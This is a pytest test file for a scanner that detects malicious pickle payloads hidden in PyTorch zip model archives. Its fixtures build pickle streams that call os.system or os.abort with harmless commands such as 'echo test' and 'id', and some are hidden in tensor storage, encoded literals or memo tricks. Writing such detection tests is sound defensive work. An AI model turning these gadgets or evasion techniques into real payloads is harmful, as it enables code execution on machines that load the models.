    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", payload)
        zipf.writestr(member_name, b"\x00" * 8)

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(issue.details.get("pickle_rule_code") == "PERSISTENT_ID" for issue in result.issues)
    assert not any(check.details.get("trusted_pytorch_archive_context") is True for check in result.checks)


def _assert_truncated_encoded_extension(tmp_path: Path, filename: str, payload: bytes) -> None:
    model_path = tmp_path / filename
    storage_blob = payload
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]


def _assert_malformed_separator_noise(tmp_path: Path, filename: str, repetitions: int) -> None:
    model_path = tmp_path / filename
    storage_blob = b"N." + (b"c" * repetitions)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def _assert_binary_literal_near_match(tmp_path: Path, filename: str, payload: bytes) -> None:
    model_path = tmp_path / filename
    storage_blob = payload
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert not any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def _assert_extensionless_pickle_selected(
    tmp_path: Path, filename: str, member_name: str, expected_member: str, finding_member: str
) -> None:
    model_path = tmp_path / filename
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zip_file.writestr(member_name, _malicious_proto0_system_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["pickle_files"] == ["archive/data.pkl", expected_member]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == finding_member
        for issue in result.issues
    )


def _assert_headerless_byte_near_match(tmp_path: Path, filename: str, payload: bytes, padding: bytes) -> None:
    model_path = tmp_path / filename
    storage_blob = payload
    storage_blob += padding * (-len(storage_blob) % 4)
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def _assert_conservative_process_source(tmp_path: Path, payload: bytes, pattern: str) -> None:
    zip_path = tmp_path / "model.pt"
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    jit_failures = [
        check
        for check in result.checks
        if check.name == "JIT/Script Code Execution Detection" and check.status == CheckStatus.FAILED
    ]
    assert any(
        check.location == f"{zip_path}:archive/data/payload.bin" and pattern in check.message for check in jit_failures
    )


def _assert_headerless_opcode_near_match(tmp_path: Path, storage_blob: bytes, filename: str) -> None:
    model_path = tmp_path / filename
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"\x00")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def _assert_storage_padding_clean(tmp_path: Path, filename: str, padding: bytes, padding_size: int) -> None:
    model_path = tmp_path / filename
    storage_blob = b"N." + (padding * padding_size)
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def _assert_decorated_torchscript_stub(
    tmp_path: Path, decorator_line: str, class_line: str, parameters_line: str, buffers_line: str
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    source_path = "archive/code/__torch__/payload.py"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            source_path,
            "\n".join(
                [
                    decorator_line,
                    class_line,
                    parameters_line,
                    buffers_line,
                    "  def forward(self: __torch__.Payload,",
                    "    x: Tensor) -> Tensor:",
                    "    return x",
                    "",
                ]
            ),
        )
        zip_file.writestr(
            "archive/code/__torch__/payload.py.debug_pkl",
            b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00.",
        )

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert any(check.details.get("file") == source_path for check in python_failures)
    assert all(check.severity == IssueSeverity.WARNING for check in python_failures)


def _assert_inexact_torchscript_pair(tmp_path: Path, filename: str, case_source_path: str, debug_path: str) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / filename, prefix="archive")
    source_path = case_source_path
    debug_pkl = b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00."
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            source_path,
            "\n".join(
                [
                    "class Payload(Module):",
                    "  __parameters__ = []",
                    "  __buffers__ = []",
                    "  def forward(self: __torch__.Payload,",
                    "    x: Tensor) -> Tensor:",
                    "    return x",
                    "",
                ]
            ),
        )
        zip_file.writestr(debug_path, debug_pkl)

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert any(check.details.get("file") == source_path for check in python_failures)
    assert any(
        issue.location == f"{model_path}:{source_path}" and issue.severity == IssueSeverity.WARNING
        for issue in result.issues
    )


def _assert_framed_pickle_without_pattern(tmp_path: Path, payload_source: bytes, pattern: str) -> None:
    zip_path = tmp_path / "model.pt"
    payload = payload_source
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert not any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and pattern in check.message
        for check in result.checks
    )


def _assert_torchscript_stub_warning(tmp_path: Path, parameters_line: str, buffers_line: str, return_line: str) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    source_path = "archive/code/__torch__/payload.py"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            source_path,
            "\n".join(
                [
                    "class Payload(Module):",
                    parameters_line,
                    buffers_line,
                    "  def forward(self: __torch__.Payload,",
                    "    x: Tensor) -> Tensor:",
                    return_line,
                    "",
                ]
            ),
        )
        zip_file.writestr(
            "archive/code/__torch__/payload.py.debug_pkl",
            b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00.",
        )

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert any(check.details.get("file") == source_path for check in python_failures)
    assert all(check.severity == IssueSeverity.WARNING for check in python_failures)


def _assert_fixed_cve_metadata(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, version: str, cve_id: str) -> None:
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", version)
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: None)
    result = scanner.scan(str(model_path))
    cve_failed = [c for c in result.checks if cve_id in c.name and c.status == CheckStatus.FAILED]
    assert len(cve_failed) == 0, (
        f"PyTorch {version} should NOT trigger {cve_id}. Failed checks: {[(c.name, c.message) for c in cve_failed]}"
    )


def _assert_runtime_cve_version(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, version: str, cve_id: str) -> None:
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", "2.10.0")
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: version)
    result = scanner.scan(str(model_path))
    cve_checks = [c for c in result.checks if cve_id in c.name]
    failed_checks = [c for c in cve_checks if c.status == CheckStatus.FAILED]
    assert len(failed_checks) > 0, (
        f"Should flag PyTorch {version} as vulnerable to {cve_id}. "
        f"Checks: {[(c.name, c.status) for c in result.checks]}"
    )
    assert failed_checks[0].details.get("detected_pytorch_version") == version
    assert failed_checks[0].details.get("pytorch_version_source") == "local_environment"
    _assert_standard_cve_details(failed_checks[0].details, cve_id, version)


def _unavailable_distributions(*args: object, **kwargs: object) -> Iterator[object]:
    del args, kwargs
    raise RuntimeError("metadata unavailable")


@pytest.mark.parametrize("field", [0, 1])
@pytest.mark.parametrize("later_window", [False, True])
@pytest.mark.parametrize("valid", [False, True])
def test_pytorch_zip_global_delimiter_inside_numeric_operand_keeps_name_ownership(
    tmp_path: Path, field: int, later_window: bool, valid: bool
) -> None:
    names = [b"mod", b"run"]
    names[field] = (b"" if valid else b"\xff") + b"!" + b"a" * 70_000 + b"K"
    stream = b"c" + b"\n".join(names) + b"\n."
    seen: list[tuple[str, str]] = []

    class RecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> type[object]:
            seen.append((module, name))
            return object

    if valid:
        RecordingUnpickler(io.BytesIO(stream)).load()
        assert seen == [(names[0].decode(), names[1].decode())]
    else:
        with pytest.raises(UnicodeDecodeError):
            RecordingUnpickler(io.BytesIO(stream)).load()
        assert seen == []

    value = b"c\xff" * 65 + b"!" * (65_536 if later_window else 0) + stream
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is valid
    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False) is valid
    result = _scan_referenced_float_storage_blob(tmp_path, "owned-delimiter.pt", b"X\xff\xff\xff\x7f" + value)
    if valid:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"


@pytest.mark.parametrize("later_window", [False, True])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_malformed_name_cannot_supply_numeric_mask_header(
    tmp_path: Path, later_window: bool, security_signal: bool
) -> None:
    stream = b"\x80\x04\x8c\x03mod\x8c\x03run\x93)R." if security_signal else b"\x80\x04N."
    value = (
        b"c\xff" * 65
        + b"!" * (65_536 if later_window else 0)
        + b"c!\xc2\x8b"
        + len(stream).to_bytes(4, "little")
        + stream
        + b"."
    )

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is security_signal
    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
        is security_signal
    )
    result = _scan_referenced_float_storage_blob(tmp_path, "malformed-name-header.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"


@pytest.mark.parametrize("unit", [b"c!C\x00", b"c!S'", b"c!V", b"c!JP\x00\x00\x00"])
@pytest.mark.parametrize("size", [1024, 4096])
@pytest.mark.parametrize("tail", [b".", b"\n!"])
def test_pytorch_zip_punctuation_name_operand_work_is_linear(unit: bytes, size: int, tail: bytes) -> None:
    class CountingBytes(bytes):
        copied_bytes = 0
        searched_bytes = 0

        def __getitem__(self, key: Any) -> Any:
            result = super().__getitem__(key)
            if isinstance(result, bytes):
                self.copied_bytes += len(result)
            return result

        def find(self, sub: Any, start: Any = 0, end: Any = None) -> int:
            limit = len(self) if end is None else end
            self.searched_bytes += max(0, limit - start)
            return super().find(sub, start, limit)

    value = CountingBytes(unit * (size // len(unit)) + tail)
    list(PyTorchZipScanner._raw_nested_pickle_literal_spans_in_range(value, 0, len(value)))

    assert value.copied_bytes <= 64 * len(value)
    assert value.searched_bytes <= 64 * len(value)


@pytest.mark.parametrize("literal_size", [4096, 5000, 8192])
@pytest.mark.parametrize("executable", [False, True])
def test_pytorch_zip_preservation_expands_leading_binunicode(
    tmp_path: Path, literal_size: int, executable: bool
) -> None:
    storage = b"X" + literal_size.to_bytes(4, "little") + b"a" * literal_size
    storage += b"0cos\nsystem\n(S'echo modelaudit'\ntR." if executable else b"0N."
    result = _scan_referenced_float_storage_blob(tmp_path, "binunicode-expanded.pt", storage)
    if executable:
        assert "archive/data/0" in result.metadata["pickle_files"]
        assert result.metadata["pickle_verdict"] == "malicious"
    else:
        assert result.success is True
        assert result.metadata["pickle_verdict"] == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("protocol", [0, 1, 4, 5])
@pytest.mark.parametrize("text", ["importé du fichier", "os.ösystem"])
@pytest.mark.parametrize("spooled", [False, True])
def test_pytorch_zip_preservation_retains_benign_unicode(
    tmp_path: Path, protocol: int, text: str, spooled: bool
) -> None:
    payload = pickle.dumps({"notes": text + "\\\n"}, protocol=protocol)
    model_path = tmp_path / "unicode-notes.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", payload)
    config = {"pickle_max_memory_read": 1} if spooled else None
    result = PyTorchZipScanner(config=config).scan(str(model_path))
    assert result.success is True
    assert result.metadata["pickle_verdict"] == "clean"
    assert not any(issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING" for issue in result.issues)


@pytest.mark.parametrize("value", ["os.\\\nsystem", b"os.\\\nsystem", b"import\xe9 du fichier\\\n"])
def test_pytorch_zip_preservation_keeps_lossless_text_signals(value: str | bytes) -> None:
    assert PyTorchZipScanner._literal_value_has_line_continuation_suspicious_text(value) is (
        not isinstance(value, bytes) or not value.startswith(b"import")
    )


def test_pytorch_zip_preservation_bounds_unicode_literal_allocations() -> None:
    payload = pickle.dumps("一" * 65536, protocol=4)
    tracemalloc.start()
    try:
        assert not PyTorchZipScanner._complete_pickle_literal_member_has_line_continuation_suspicious_text(payload)
        _current, peak = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()
    assert peak < 8 * len(payload)


def _assert_context_discovery_incomplete(result: ScanResult, *, expected_exit_code: int = 2) -> None:
    from modelaudit.models import ModelAuditResultModel

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.name == "Pickle Discovery"
        and check.details.get("analysis_incomplete") is True
        and "archive/data/0" in check.details.get("zip_entries", [])
        for check in result.checks
    )
    assert should_cache_scan_result(result.to_dict(include_private_metadata=True)) is False
    aggregate = ModelAuditResultModel(
        bytes_scanned=0,
        files_scanned=1,
        has_errors=False,
        start_time=0.0,
        duration=0.0,
        total_checks=0,
        passed_checks=0,
        failed_checks=0,
    )
    aggregate.aggregate_scan_result_direct(result)
    assert determine_exit_code(aggregate) == expected_exit_code


@pytest.mark.parametrize(
    "extension_opcode",
    [
        pytest.param(b"\x82\x01", id="ext1"),
        pytest.param(b"\x83\x01\x00", id="ext2"),
        pytest.param(b"\x84\x01\x00\x00\x00", id="ext4"),
    ],
)
@pytest.mark.parametrize("inside_numeric_operand", [False, True], ids=["callable", "numeric-near-match"])
def test_pytorch_zip_context_extension_after_impossible_prefix(
    tmp_path: Path, extension_opcode: bytes, inside_numeric_operand: bool
) -> None:
    tail = extension_opcode + b")R."
    if inside_numeric_operand:
        tail = b"G" + tail.ljust(8, b"!") + b"."
    storage_blob = b"X\xff\xff\xff\x7f" + b"!" * 128 + tail + b"!" * (65536 + 16)

    result = _scan_referenced_float_storage_blob(tmp_path, "context-extension.pt", storage_blob)

    if inside_numeric_operand:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    else:
        _assert_context_discovery_incomplete(result)


def _context_memo_pickle(memo_encoding: str, *, pop_operands: bool) -> bytes:
    argument_store, module_store, name_store, operand_loads, argument_load = {
        "text": (b"p2\n", b"p0\n", b"p1\n", b"g0\ng1\n", b"g2\n"),
        "zero-padded": (b"p02\n", b"p00\n", b"p01\n", b"g000\ng001\n", b"g002\n"),
        "binary": (b"q\x02", b"q\x00", b"q\x01", b"h\x00h\x01", b"h\x02"),
        "long-binary": (
            b"r\x02\x00\x00\x00",
            b"r\x00\x00\x00\x00",
            b"r\x01\x00\x00\x00",
            b"j\x00\x00\x00\x00j\x01\x00\x00\x00",
            b"j\x02\x00\x00\x00",
        ),
        "memoize": (b"\x94", b"\x94", b"\x94", b"h\x01h\x02", b"h\x00"),
    }[memo_encoding]
    return (
        b"S'example'\n\x85"
        + argument_store
        + b"0S'os'\n"
        + module_store
        + b"0S'system'\n"
        + name_store
        + b"0"
        + operand_loads
        + (b"00" if pop_operands else b"")
        + b"N0" * 33000
        + b"\x93"
        + argument_load
        + b"R."
    )


@pytest.mark.parametrize("memo_encoding", ["text", "zero-padded", "binary", "long-binary", "memoize"])
@pytest.mark.parametrize("pop_operands", [False, True], ids=["live", "popped-near-match"])
def test_pytorch_zip_context_memo_operands_across_candidate_boundary(
    tmp_path: Path, memo_encoding: str, pop_operands: bool
) -> None:
    payload = _context_memo_pickle(memo_encoding, pop_operands=pop_operands)
    result = _scan_referenced_float_storage_blob(tmp_path, "context-memo.pt", b"X\xff\xff\xff\x7f" + payload)

    if pop_operands:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    else:
        _assert_context_discovery_incomplete(result)


@pytest.mark.parametrize(
    ("prefix", "live_operands"),
    [
        pytest.param(b"S'mod'\np0\nS'run'\np1\n", True, id="put-retains-stack"),
        pytest.param(b"S'mod'\nq\x00S'run'\nq\x01", True, id="binput-retains-stack"),
        pytest.param(b"S'mod'\nr\x00\x00\x00\x00S'run'\nr\x01\x00\x00\x00", True, id="long-binput-retains-stack"),
        pytest.param(b"S'mod'\n\x940S'run'\n\x940h\x00h\x01", True, id="memoize-reloads"),
        pytest.param(b"S'mod'\np10\n0S'run'\n\x940g10\ng1\n", True, id="memoize-after-sparse-explicit"),
        pytest.param(b"S'mod'\np0\n0S'run'\np1\n0g00\ng01\n", True, id="canonical-text-keys"),
        pytest.param(b"S'mod'\np0\n0Np0\n0S'run'\np1\n0g0\ng1\n", False, id="overwrite-string-with-none"),
        pytest.param(b"S'mod'\np0\n0S'run'\np0\n0g0\ng0\n", True, id="overwrite-string-with-string"),
        pytest.param(b"S'mod'\nS'run'\ng8\n", False, id="undefined-get"),
        pytest.param(b"S'mod'\nS'run'\nh\x08", False, id="undefined-binget"),
        pytest.param(b"S'mod'\nS'run'\nj\x08\x00\x00\x00", False, id="undefined-long-binget"),
        pytest.param(b"S'mod'\nS'run'\n(p0\n", False, id="put-mark"),
        pytest.param(b"S'mod'\nS'run'\n(\x94", False, id="memoize-mark"),
        pytest.param(b"S'mod'\np0\n0S'run'\np1\n0g0\ng1\n.", False, id="stop"),
        pytest.param(b"S'mod'\np0\n0S'run'\np1\n0g0\ng1\n!", False, id="malformed"),
    ],
)
def test_pytorch_zip_context_memo_string_liveness(prefix: bytes, live_operands: bool) -> None:
    limit = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    padding_size = limit - len(prefix)
    candidate = prefix + b"N0" * (padding_size // 2) + b"N" * (padding_size % 2)

    assert PyTorchZipScanner._truncated_text_pickle_has_live_string_operands(candidate) is live_operands


@pytest.mark.parametrize(
    "candidate",
    [
        pytest.param(b"! (N0\x82\x01o", id="live-mark"),
        pytest.param(
            b"(" + b"N" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES - 2) + b"\x82\x01)R.",
            id="extension-operand-crosses-recovered-window",
        ),
    ],
)
def test_pytorch_zip_context_trailing_extension_recovers_mark(candidate: bytes) -> None:
    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(candidate, sample_is_prefix=False)


@pytest.mark.parametrize("mode", ["raw", "trailing", "window"])
@pytest.mark.parametrize("after_budget", [False, True])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_literal_boundary_keeps_sibling_depth(mode: str, after_budget: bool, security_signal: bool) -> None:
    value = b"C\x01P0" * 100
    if security_signal:
        payload = b"cos\nsystem\n)R."
        value += b"C" + bytes([len(payload)]) + payload
    value += b"N."
    if after_budget:
        value = b"c!" * 66 + b"!" * 70000 + value

    if mode == "raw":
        result = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)
    elif mode == "trailing":
        result = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
    else:
        result = PyTorchZipScanner._raw_nested_window_has_literal_security_stream(value, 0, len(value))

    assert result is security_signal


def test_pytorch_zip_literal_boundary_flat_storage_stays_clean(tmp_path: Path) -> None:
    value = b"X\xff\xff\xff\x7f" + b"C\x01P0" * 10 + b"N."
    result = _scan_referenced_float_storage_blob(tmp_path, "flat-sibling-literals.pt", value)

    assert result.success is True
    assert result.metadata["pickle_verdict"] == "clean"
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert "scan_outcome" not in result.metadata
    assert should_cache_scan_result(result.to_dict()) is True
    aggregate = scan_model_directory_or_file(str(tmp_path / "flat-sibling-literals.pt"), cache_enabled=False)
    assert determine_exit_code(aggregate) == 0


@pytest.mark.parametrize("encoding", ["base64", "hex"])
@pytest.mark.parametrize("later_window", [False, True])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_literal_boundary_encoded_storage_preserves_outcome(
    tmp_path: Path, encoding: str, later_window: bool, security_signal: bool
) -> None:
    payload = b"cos\nsystem\n(S'example'\ntR." if security_signal else b"x" * 32
    encoded = base64.b64encode(payload) if encoding == "base64" else binascii.hexlify(payload)
    value = b"X\xff\xff\xff\x7f" + b"c!" * 66 + b"!" * (70000 if later_window else 0)
    value += b"S'" + encoded + b"'\n."
    name = f"encoded-literal-{encoding}-{later_window}-{security_signal}.pt"
    result = _scan_referenced_float_storage_blob(tmp_path, name, value)

    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert result.metadata["pickle_verdict"] == "clean"
    if security_signal:
        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any("could not be inspected for hidden pickle payloads" in issue.message for issue in result.issues)
        assert should_cache_scan_result(result.to_dict()) is False
        _assert_pytorch_zip_inconclusive_not_cached(
            tmp_path / name,
            tmp_path / f"cache-{encoding}-{later_window}",
            "pytorch_zip_pickle_discovery_incomplete",
            expected_success=False,
            expected_exit_code=2,
        )
    else:
        assert result.success is True
        assert "scan_outcome" not in result.metadata
        assert should_cache_scan_result(result.to_dict()) is True


@pytest.mark.parametrize("operand_state", ["live", "popped", "overwritten"])
def test_pytorch_zip_context_delayed_memo_loads_preserve_stack_state(tmp_path: Path, operand_state: str) -> None:
    payload = _context_memo_pickle("text", pop_operands=operand_state == "popped")
    overwrite = b"Np0\n0Np1\n0" if operand_state == "overwritten" else b""
    payload = payload.replace(b"g0\ng1\n", b"N0" * 5000 + overwrite + b"g0\ng1\n", 1)

    result = _scan_referenced_float_storage_blob(tmp_path, "context-delayed-memo.pt", b"X\xff\xff\xff\x7f" + payload)

    if operand_state == "live":
        _assert_context_discovery_incomplete(result)
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


def test_pytorch_zip_context_delayed_memo_beyond_recovery_cap_is_inconclusive(tmp_path: Path) -> None:
    payload = _context_memo_pickle("text", pop_operands=False)
    recovery_cap = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES * 4
    payload = payload.replace(b"g0\ng1\n", b"N0" * (recovery_cap // 2 + 1) + b"g0\ng1\n", 1)

    result = _scan_referenced_float_storage_blob(tmp_path, "context-capped-memo.pt", b"X\xff\xff\xff\x7f" + payload)

    _assert_context_discovery_incomplete(result)


@pytest.mark.parametrize("mode", ["raw", "decoded", "trailing", "window"])
@pytest.mark.parametrize(
    "sibling, depth",
    [(b"C\x01P0", 0), (b"C\x01P0", 7), (b"\x8c\x01P0", 0), (b"\x8c\x01P0", 6), (b"S'R'\n0", 0), (b"S'R'\n0", 6)],
)
def test_pytorch_zip_literal_boundary_budget_fallback_keeps_siblings_outside_payload(
    mode: str, sibling: bytes, depth: int
) -> None:
    payload = b"c\xff" * 65 + b"!" * 70000
    value = b"B" + len(payload).to_bytes(4, "little") + payload + sibling * 10 + b"N."

    if mode in {"raw", "decoded"}:
        result = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, fail_closed_on_candidate_budget=mode == "raw", nested_literal_depth=depth
        )
    elif mode == "trailing":
        result = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=False, nested_literal_depth=depth
        )
    else:
        result = PyTorchZipScanner._raw_nested_window_has_literal_security_stream(
            value, 0, len(value), nested_literal_depth=depth
        )

    assert result is False


@pytest.mark.parametrize("mode", ["raw", "decoded", "trailing", "window"])
@pytest.mark.parametrize("continuation", [b".", b"\x8c\x01.0."])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_literal_boundary_exhausted_payload_retains_continuation(
    mode: str, continuation: bytes, security_signal: bool
) -> None:
    nested = b"\x8c\x02os\x8c\x06system" + (b"\x93)R" if security_signal else b"00N")
    payload = b"c!" * 65 + b"!" * 70000 + nested
    value = b"B" + len(payload).to_bytes(4, "little") + payload + continuation

    if mode in {"raw", "decoded"}:
        result = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, fail_closed_on_candidate_budget=mode == "raw"
        )
    elif mode == "trailing":
        result = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
    else:
        result = PyTorchZipScanner._raw_nested_window_has_literal_security_stream(value, 0, len(value))

    assert result is security_signal


@pytest.mark.parametrize(
    "extension_opcode",
    [
        pytest.param(b"\x82\x01", id="ext1"),
        pytest.param(b"\x83\x01\x00", id="ext2"),
        pytest.param(b"\x84\x01\x00\x00\x00", id="ext4"),
    ],
)
def test_pytorch_zip_context_unknown_extension_bytes_are_tensor_noise(tmp_path: Path, extension_opcode: bytes) -> None:
    storage_blob = b"X\xff\xff\xff\x7f" + b"!" * 128 + extension_opcode + b"\xff" + b"!" * (65536 + 16)

    result = _scan_referenced_float_storage_blob(tmp_path, "context-unknown-extension.pt", storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


@pytest.mark.parametrize("native_case", ["numeric-prefix", "length-header", "float-prefix"])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_context_numeric_ownership_native_archives(
    tmp_path: Path, native_case: str, security_signal: bool
) -> None:
    from modelaudit.models import ModelAuditResultModel

    expected_call: tuple[str, str, tuple[object, ...]]
    if native_case == "numeric-prefix":
        payload = b"cos\nabort\n)R." if security_signal else b"co\xffs\nabort\n)R."
        storage = b"X\xff\xff\xff\x7f" + b"!" * 128 + b"K" + payload + b"!" * 65540
        storage += b"!" * (-len(storage) % 4)
        expected_call = ("os", "abort", ())
    elif native_case == "length-header":
        payload = b"cos\nsystem\nC\x09echo test\x85R." if security_signal else b"co\xffs\nsystem\nC\x09echo test\x85R."
        storage = b"X\xff\xff\xffK" + payload + b"!" * 70000
        expected_call = ("os", "system", (b"echo test",))
    else:
        payload = b"\x80\x04\x8c\x02os\x8c\x06system" + (b"\x93C\x02id\x85R." if security_signal else b"00N.")
        storage = b"N.!G" + payload
        expected_call = ("os", "system", (b"id",))

    calls: list[tuple[str, str, tuple[object, ...]]] = []

    class RecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> Any:
            def record(*args: object) -> None:
                calls.append((module, name, args))

            return record

    if security_signal:
        RecordingUnpickler(io.BytesIO(payload)).load()
        assert calls == [expected_call]

    result = _scan_referenced_float_storage_blob(tmp_path, f"numeric-ownership-{native_case}.pt", storage)
    if not security_signal:
        assert result.success is True
        assert result.metadata["pickle_verdict"] == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert should_cache_scan_result(result.to_dict()) is True
    elif native_case == "length-header":
        # The independent stream starting at byte 5 also produces a confirmed security finding.
        finding = next(c for c in result.checks if c.name == "Embedded Pickle Payload")
        assert finding.severity == IssueSeverity.CRITICAL
        assert finding.details["offset"] == 5
        assert finding.details["callable"] == "os\nsystem"
        _assert_context_discovery_incomplete(result, expected_exit_code=1)
    elif native_case != "float-prefix":
        _assert_context_discovery_incomplete(result)
    else:
        assert result.metadata["pickle_verdict"] == "malicious"
        assert "archive/data/0" in result.metadata["pickle_files"]
        assert should_cache_scan_result(result.to_dict()) is False
        aggregate = ModelAuditResultModel(
            bytes_scanned=0,
            files_scanned=1,
            has_errors=False,
            start_time=0.0,
            duration=0.0,
            total_checks=0,
            passed_checks=0,
            failed_checks=0,
        )
        aggregate.aggregate_scan_result_direct(result)
        assert determine_exit_code(aggregate) == 1


@pytest.mark.parametrize("later_window", [False, True])
@pytest.mark.parametrize("operand_size", [1, 4, 8])
def test_pytorch_zip_context_numeric_ownership_crosses_fallback_boundary(
    tmp_path: Path, later_window: bool, operand_size: int
) -> None:
    header = {1: b"K", 4: b"J", 8: b"G"}[operand_size]
    # Padding inside the inferred number aligns its end with a genuine opcode.
    value = b"c!" * 65 + b"!" * (70000 if later_window else 0)
    value += header + b"!" * (operand_size - 1) + b"cos\nabort\n)R."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)
    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
